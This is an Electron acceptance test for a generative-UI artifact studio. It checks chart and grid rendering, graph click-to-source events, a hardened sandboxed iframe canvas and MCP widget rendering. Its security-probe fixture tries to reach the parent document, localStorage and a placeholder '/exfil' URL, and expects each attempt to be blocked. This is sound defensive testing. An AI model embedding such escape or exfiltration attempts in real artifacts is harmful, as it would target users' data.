"use strict";

/**
 * Isolated Windows desktop acceptance for Wave 3 B2: Next-Gen Generative UI &
 * Sandboxed Interactive Artifact Studio.
 *
 * Proves inside real Electron + real Pi RPC + loopback scripted provider:
 * 1. Tier-1 upgraded declarative UI: SVG Line, Area, Scatter charts, Sortable &
 *    Filterable Data Grid, compound multi-control filters (slider + select + search).
 * 2. Interactive Zoomable / Pannable Architecture + Mermaid graph where clicking
 *    a source-linked node dispatches `beichen:open-file-reference`.
 * 3. Tier-2 Hardened Sandboxed Interactive Canvas:
 *    - `<iframe sandbox="allow-scripts">` ONLY (NEVER allow-same-origin)
 *    - Strict `default-src 'none'` CSP blocks external fetch
 *    - Opaque origin blocks `window.parent.document`, `window.top.beichen`, `localStorage`
 *    - Validated `--wb-*` theme tokens injected & readable inside sandbox
 *    - Bidirectional `postMessage` action bridge delivers validated actions to host
 * 4. MCP App `ui://` resource rendered inside the same hardened sandbox.
 * 5. Verification Screenshot / DOM Replay captured via `captureVerificationArtifact`
 *    and replayed in the Artifacts panel.
 *
 * Usage:
 *   BEICHEN_GENUI_STUDIO_QA=<new empty temp folder named beichen-genui-studio-qa-*> electron tests/genui-studio-electron.cjs
 */

const assert = require("node:assert/strict");
const children = require("node:child_process");
const fs = require("node:fs");
const path = require("node:path");
const { setTimeout: delay } = require("node:timers/promises");
const { app, BrowserWindow } = require("electron");
const shellUi = require("./fixtures/shell-ui.cjs");
const { startScriptedProvider } = require("./fixtures/scripted-provider.cjs");
const { pickExpression } = require("./helpers/kit-select.cjs");

const qaRoot = process.env.BEICHEN_GENUI_STUDIO_QA;
if (!qaRoot || !fs.existsSync(qaRoot) || !/^beichen-genui-studio-qa-/.test(path.basename(qaRoot)) || fs.readdirSync(qaRoot).length) {
  process.stderr.write("Set BEICHEN_GENUI_STUDIO_QA to a new empty folder named beichen-genui-studio-qa-*\n");
  process.exit(1);
}

const root = fs.realpathSync.native(qaRoot);
const profile = path.join(root, "app");
const project = path.join(root, "project");
const agent = path.join(root, "agent");
const screens = path.join(root, "screens");
const report = { startedAt: new Date().toISOString(), checks: {}, consoleErrors: [], screenshots: [] };

const TINY_PNG =
  "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAQAAAAECAYAAACp8Z5+AAAAHklEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==";

const git = (...args) => children.execFileSync("git", ["-C", project, ...args], {
  windowsHide: true,
  encoding: "utf8",
  env: { ...process.env, GIT_CONFIG_NOSYSTEM: "1", GIT_CONFIG_GLOBAL: "NUL" },
});

for (const directory of [profile, project, agent, screens, path.join(root, "chromium"), path.join(root, "home"), path.join(root, "appdata")]) {
  fs.mkdirSync(directory, { recursive: true });
}
app.setPath("userData", profile);
app.setPath("sessionData", path.join(root, "chromium"));
app.setPath("home", path.join(root, "home"));
app.setPath("appData", path.join(root, "appdata"));
app.commandLine.appendSwitch("disable-background-networking");
app.commandLine.appendSwitch("disable-renderer-backgrounding");
app.commandLine.appendSwitch("disable-background-timer-throttling");
app.on("browser-window-created", (_event, window) => {
  window.show = () => {};
  window.setBounds({ x: 0, y: 0, width: 1440, height: 920 });
});

process.env.PI_OFFLINE = "1";
process.env.PI_CODING_AGENT_DIR = agent;
delete process.env.PI_CODING_AGENT_SESSION_DIR;
delete process.env.VITE_DEV_SERVER_URL;

const studioChartsArtifact = {
  controls: [
    { id: "region", label: "Region", kind: "select", initial: "eu", options: ["eu", "us"] },
    { id: "maxMs", label: "Max ms", kind: "slider", min: 50, max: 400, step: 50, initial: 350 },
    { id: "q", label: "Route", kind: "search", initial: "", placeholder: "Search route" },
  ],
  datasets: [{
    id: "metrics",
    columns: [
      { id: "route", label: "Route", type: "string" },
      { id: "region", label: "Region", type: "string" },
      { id: "series", label: "Tier", type: "string" },
      { id: "ms", label: "Latency", type: "number" },
      { id: "rps", label: "RPS", type: "number" },
    ],
    rows: [
      ["/api/alpha", "eu", "edge", 110, 420],
      ["/api/beta", "eu", "origin", 240, 260],
      ["/api/gamma", "eu", "edge", 175, 340],
      ["/api/delta", "us", "edge", 95, 510],
    ],
  }],
  views: [
    {
      id: "grid",
      title: "Route Grid",
      kind: "table",
      datasetId: "metrics",
      sortable: true,
      filterable: true,
      filters: [
        { controlId: "region", columnId: "region", op: "eq" },
        { controlId: "maxMs", columnId: "ms", op: "lte" },
        { controlId: "q", columnId: "route", op: "contains" },
      ],
    },
    { id: "line", title: "Latency Trend", kind: "line", datasetId: "metrics", labelColumn: "route", valueColumn: "ms", seriesColumn: "series" },
    { id: "area", title: "RPS Area", kind: "area", datasetId: "metrics", labelColumn: "route", valueColumn: "rps" },
    { id: "scatter", title: "Latency vs RPS", kind: "scatter", datasetId: "metrics", xColumn: "ms", yColumn: "rps", labelColumn: "route", seriesColumn: "region" },
  ],
};

const studioArchArtifact = {
  overview: "Live GenUI Studio pipeline",
  nodes: [
    { id: "entry", label: "Entry Module", description: "Main file", source: { path: "src/sample.ts", line: 2 } },
    { id: "engine", label: "Chart Engine", description: "SVG renderer" },
  ],
  edges: [{ from: "entry", to: "engine", label: "renders" }],
  mermaid: 'flowchart LR\n  entry["Entry Module"] --> engine["Chart Engine"]\n  click entry "src/sample.ts:2"\n',
};

const securityProbeCanvasHtml = `
<div style="padding:12px">
  <h3 style="margin:0 0 8px">Security & Theme Probe</h3>
  <p id="probe-status">Running…</p>
  <button id="send-probe" type="button">Send Probe</button>
</div>
<script>
(async function () {
  var parentBlocked = false;
  try { void window.parent.document.title; } catch (e) { parentBlocked = true; }
  var topBlocked = false;
  try { void window.top.beichen; } catch (e) { topBlocked = true; }
  var storageBlocked = false;
  try { window.localStorage.getItem("beichen"); } catch (e) { storageBlocked = true; }
  var fetchBlocked = false;
  try {
    await fetch("https://example.invalid/exfil");
  } catch (e) {
    fetchBlocked = true;
  }
  var accent = getComputedStyle(document.documentElement).getPropertyValue("--wb-accent").trim();
  var payload = {
    parentBlocked: parentBlocked,
    topBlocked: topBlocked,
    storageBlocked: storageBlocked,
    fetchBlocked: fetchBlocked,
    hasThemeToken: Boolean(accent)
  };
  document.getElementById("probe-status").textContent = JSON.stringify(payload);
  function send() {
    if (window.beichenCanvas) {
      window.beichenCanvas.sendAction("security-probe", payload);
    }
  }
  document.getElementById("send-probe").addEventListener("click", send);
  setTimeout(send, 120);
})();
</script>
`;

const scripts = {
  session: ({ stepInTurn }) => {
    const steps = [
      { delay: 40, tool: { id: "call-charts", name: "publish_artifact", arguments: { kind: "interactive", title: "Studio Charts", content: studioChartsArtifact } } },
      { delay: 40, tool: { id: "call-arch", name: "publish_artifact", arguments: { kind: "architecture", title: "Studio Graph", content: studioArchArtifact } } },
      { delay: 40, tool: { id: "call-canvas", name: "publish_artifact", arguments: {
        kind: "canvas",
        title: "Security Probe Canvas",
        content: { overview: "Hardened sandbox probe", html: securityProbeCanvasHtml, allowedActions: ["security-probe"] },
      } } },
      { delay: 40, tool: { id: "call-mcp", name: "publish_artifact", arguments: {
        kind: "canvas",
        title: "MCP UI Widget",
        content: { overview: "Workspace MCP ui:// resource", mcpUi: { serverId: "demo-mcp", uri: "ui://demo-mcp/widget.html" }, allowedActions: ["mcp-action"] },
      } } },
      { delay: 40, text: "Published all GenUI Studio artifacts." },
    ];
    return steps[Math.min(stepInTurn, steps.length - 1)];
  },
};

async function until(read, accepts, label, timeout = 45_000) {
  const deadline = Date.now() + timeout;
  let value;
  while (Date.now() < deadline) {
    value = await read();
    if (accepts(value)) return value;
    await delay(60);
  }
  throw new Error("Timed out: " + label + " " + JSON.stringify(value)?.slice(0, 1500));
}

let provider;
void (async () => {
  git("init", "-q", "-b", "main");
  git("config", "core.autocrlf", "false");
  fs.mkdirSync(path.join(project, "src"), { recursive: true });
  fs.writeFileSync(path.join(project, "src", "sample.ts"), "export const a = 1;\nexport const b = 2;\n");
  fs.mkdirSync(path.join(project, ".beichen", "mcp-ui", "demo-mcp"), { recursive: true });
  fs.writeFileSync(
    path.join(project, ".beichen", "mcp-ui", "demo-mcp", "widget.html"),
    `<div id="mcp-root">MCP Live Widget</div><script>setTimeout(function(){ window.beichenCanvas && window.beichenCanvas.sendAction("mcp-action", { ok: true }); }, 100);</script>`,
  );
  git("add", "-A");
  git("-c", "user.name=Fixture", "-c", "user.email=fixture@example.invalid", "-c", "commit.gpgsign=false", "commit", "-qm", "baseline");

  provider = await startScriptedProvider({ scripts, defaultScript: "session" });
  fs.writeFileSync(path.join(agent, "models.json"), JSON.stringify({
    providers: {
      fixture: {
        baseUrl: provider.url,
        api: "openai-completions",
        apiKey: "loopback-fixture",
        models: [{ id: "main-model", name: "main-model", reasoning: false, input: ["text"], contextWindow: 32768, maxTokens: 4096,
          cost: { input: 0, output: 0, cacheRead: 0, cacheWrite: 0 } }],
      },
    },
  }));
  fs.writeFileSync(path.join(agent, "settings.json"), JSON.stringify({
    defaultProvider: "fixture", defaultModel: "main-model", defaultThinkingLevel: "off", retry: { enabled: false },
  }));
  fs.writeFileSync(path.join(profile, "beichen-settings.json"), JSON.stringify({
    securityNoticeAcceptedVersion: 1,
    defaults: { cwd: project, surface: "codex", profile: "codex", provider: "fixture", modelId: "main-model", thinkingLevel: "off", contextPolicy: "off" },
  }));

  process.argv.push("--capture-locale=en");
  require("../electron/main.cjs");
  await app.whenReady();

  const window = await until(() => BrowserWindow.getAllWindows()[0], Boolean, "window");
  window.webContents.on("console-message", (_event, level, message) => {
    if (level >= 2 || /Content Security Policy|CSP|sandbox|frame|script/i.test(message)) {
      report.consoleErrors.push(message);
    }
  });
  const js = (source) => window.webContents.executeJavaScript(source);
  const evaluate = (fn, ...args) => js("(" + fn.toString() + ")(" + args.map((v) => JSON.stringify(v)).join(",") + ")");
  const click = (selector, label) => until(() => evaluate((query, text) => {
    const element = [...document.querySelectorAll(query)].find((item) => !item.disabled && item.offsetParent !== null &&
      (text === null || item.textContent.trim() === text));
    element?.click();
    return Boolean(element);
  }, selector, label ?? null), Boolean, "click " + selector + " " + label);
  const state = () => js("window.beichen.command({ type: 'get_state' })");

  await until(() => js("typeof window.beichen?.command === 'function' && Boolean(document.querySelector('.wb-view-switch'))"), Boolean, "preload");
  await js(shellUi.openView("Code"));

  // Trigger scripted turn that publishes all 4 artifacts.
  await until(() => evaluate((text) => {
    const field = document.querySelector("main.wb-conversation textarea");
    if (!field || field.disabled) return false;
    Object.getOwnPropertyDescriptor(Object.getPrototypeOf(field), "value").set.call(field, text);
    field.dispatchEvent(new Event("input", { bubbles: true }));
    return true;
  }, "Publish GenUI Studio fixtures"), Boolean, "composer");
  await click("main.wb-conversation button.send-button", null);
  await until(state, (v) => v && !v.isStreaming && !v.pendingMessageCount && provider.requests.length >= 5, "scripted turn", 60_000);

  await js(shellUi.openPanel("Artifacts"));

  const pickArtifactByTitle = async (title) => {
    const items = await until(
      () => js("window.beichen.listWorkbenchArtifacts()"),
      (list) => Array.isArray(list) && list.some((item) => item.title === title),
      `artifact listed: ${title}`,
    );
    const target = items.find((item) => item.title === title);
    await until(() => js(pickExpression(".wb-artifact-picker", target.id)), Boolean, `select ${title}`);
    return target;
  };

  // 1. Verify Tier-1 Charts (line, area, scatter) + Sortable Data Grid + Compound Filters.
  await pickArtifactByTitle("Studio Charts");
  await until(() => js("document.querySelectorAll('.wb-chart-card[data-chart-kind]').length"), (n) => n === 3, "3 SVG chart cards (line/area/scatter)");
  const chartKinds = await js("[...document.querySelectorAll('.wb-chart-card[data-chart-kind]')].map(e => e.dataset.chartKind).sort()");
  assert.deepEqual(chartKinds, ["area", "line", "scatter"]);
  const gridRowsBefore = await js("document.querySelectorAll('.wb-artifact-table tbody tr').length");
  assert.equal(gridRowsBefore, 3);
  // Click Latency header to sort ascending -> /api/alpha (110) first; click again -> /api/beta (240) first.
  await click(".wb-grid-sort-btn", "Latency");
  const firstAsc = await js("document.querySelector('.wb-artifact-table tbody tr td')?.textContent");
  assert.equal(firstAsc, "/api/alpha");
  await click(".wb-grid-sort-btn", "Latency");
  const firstDesc = await js("document.querySelector('.wb-artifact-table tbody tr td')?.textContent");
  assert.equal(firstDesc, "/api/beta");
  report.checks.tier1ChartsAndGrid = true;

  // 2. Verify Zoomable Architecture + Mermaid Graph + click-node-to-source custom event.
  await pickArtifactByTitle("Studio Graph");
  await until(() => js("Boolean(document.querySelector('.wb-zoom-graph'))"), Boolean, "zoomable graph mounted");
  await js(`(() => {
    window.__capturedFileRefs = [];
    window.addEventListener("beichen:open-file-reference", (ev) => {
      window.__capturedFileRefs.push(ev.detail);
    });
  })()`);
  // Switch to Nodes mode and click linked node.
  await click(".wb-zoom-toolbar button", "Nodes");
  await click(".wb-zoom-arch-node[data-node-id='entry']", null);
  const capturedRefs = await until(() => js("window.__capturedFileRefs"), (arr) => Array.isArray(arr) && arr.length >= 1, "open-file-reference event");
  assert.equal(capturedRefs[0].path, "src/sample.ts");
  assert.equal(capturedRefs[0].line, 2);
  report.checks.zoomableGraphClickToSource = capturedRefs[0];

  // 3. Verify Tier-2 Hardened Sandboxed Canvas + Zero Parent/Network Access + postMessage action delivery.
  // Re-open Artifacts panel because step 2's click-to-source navigated the Inspector to src/sample.ts!
  await js(shellUi.openPanel("Artifacts"));
  await js(`(() => {
    window.__securityProbePayload = null;
    window.addEventListener("message", (ev) => {
      if (ev.origin === "null" && ev.data && ev.data.type === "action" && ev.data.actionId === "security-probe") {
        window.__securityProbePayload = ev.data.payload;
      }
    });
  })()`);
  await pickArtifactByTitle("Security Probe Canvas");
  await until(() => js("Boolean(document.querySelector('iframe.wb-canvas-frame'))"), Boolean, "sandboxed iframe mounted");
  const iframeInfo = await js(`(() => {
    const f = document.querySelector("iframe.wb-canvas-frame");
    return {
      sandbox: f.getAttribute("sandbox"),
      src: f.getAttribute("src"),
      hasCsp: f.getAttribute("data-csp") === "default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:;",
      pwned: window.__canvasPwned ?? null
    };
  })()`);
  assert.equal(iframeInfo.sandbox, "allow-scripts", "CRITICAL: sandbox attribute MUST be allow-scripts ONLY");
  assert.match(iframeInfo.src, /^beichen-canvas:\/\/render\/artifact\//, "iframe loads via isolated beichen-canvas protocol");
  assert.equal(iframeInfo.hasCsp, true, "CSP policy must match exact default-src 'none' directive");
  assert.equal(iframeInfo.pwned, null);

  const probeStatus = await until(
    () => js("document.querySelector('.wb-canvas-status')?.textContent ?? ''"),
    (text) => text.includes("security-probe") && text.includes("Delivered"),
    "sandboxed canvas postMessage security-probe delivered",
  );
  const probePayload = await until(
    () => js("window.__securityProbePayload"),
    (p) => Boolean(p && typeof p === "object"),
    "security probe payload received from opaque null origin",
  );
  assert.deepEqual(probePayload, {
    parentBlocked: true,
    topBlocked: true,
    storageBlocked: true,
    fetchBlocked: true,
    hasThemeToken: true,
  });
  report.checks.sandboxedCanvas = { ...iframeInfo, probeStatus, probePayload };

  // 4. Verify MCP ui:// resource rendering inside Sandboxed Canvas.
  await pickArtifactByTitle("MCP UI Widget");
  const mcpStatus = await until(
    () => js("document.querySelector('.wb-canvas-status')?.textContent ?? ''"),
    (text) => text.includes("mcp-action") && text.includes("Delivered"),
    "MCP ui:// widget rendered and delivered postMessage action",
  );
  const mcpSandbox = await js("document.querySelector('iframe.wb-canvas-frame')?.getAttribute('sandbox')");
  assert.equal(mcpSandbox, "allow-scripts");
  report.checks.mcpUiCanvas = { sandbox: mcpSandbox, status: mcpStatus };

  // 5. Verify Verification Screenshot / DOM Replay capture via preload IPC.
  const captured = await js(`window.beichen.captureVerificationArtifact(${JSON.stringify({
    title: "Studio Verification Snapshot",
    pngDataUrl: TINY_PNG,
    domSummary: "<section>All GenUI Studio checks passed</section>",
    url: "http://127.0.0.1:4173/studio",
    checks: [
      { name: "Charts visible", passed: true, detail: "3 SVG charts rendered" },
      { name: "Canvas sandboxed", passed: true, detail: "allow-scripts only" },
    ],
  })})`);
  assert.equal(captured.kind, "verification");
  await pickArtifactByTitle("Studio Verification Snapshot");
  await until(() => js("Boolean(document.querySelector('.wb-verify-replay img.wb-verify-shot-img'))"), Boolean, "verification screenshot rendered");
  const domText = await js("document.querySelector('.wb-verify-dom')?.textContent ?? ''");
  assert.match(domText, /All GenUI Studio checks passed/);
  report.checks.verificationReplay = { id: captured.id, domText };

  report.ok = true;
})().catch((error) => {
  report.error = error.stack;
  report.ok = false;
}).finally(async () => {
  report.finishedAt = new Date().toISOString();
  fs.writeFileSync(path.join(root, "report.json"), JSON.stringify(report, null, 2) + "\n");
  await provider?.close();
  app.once("will-quit", () => { if (report.ok !== true) app.exit(1); });
  app.quit();
});
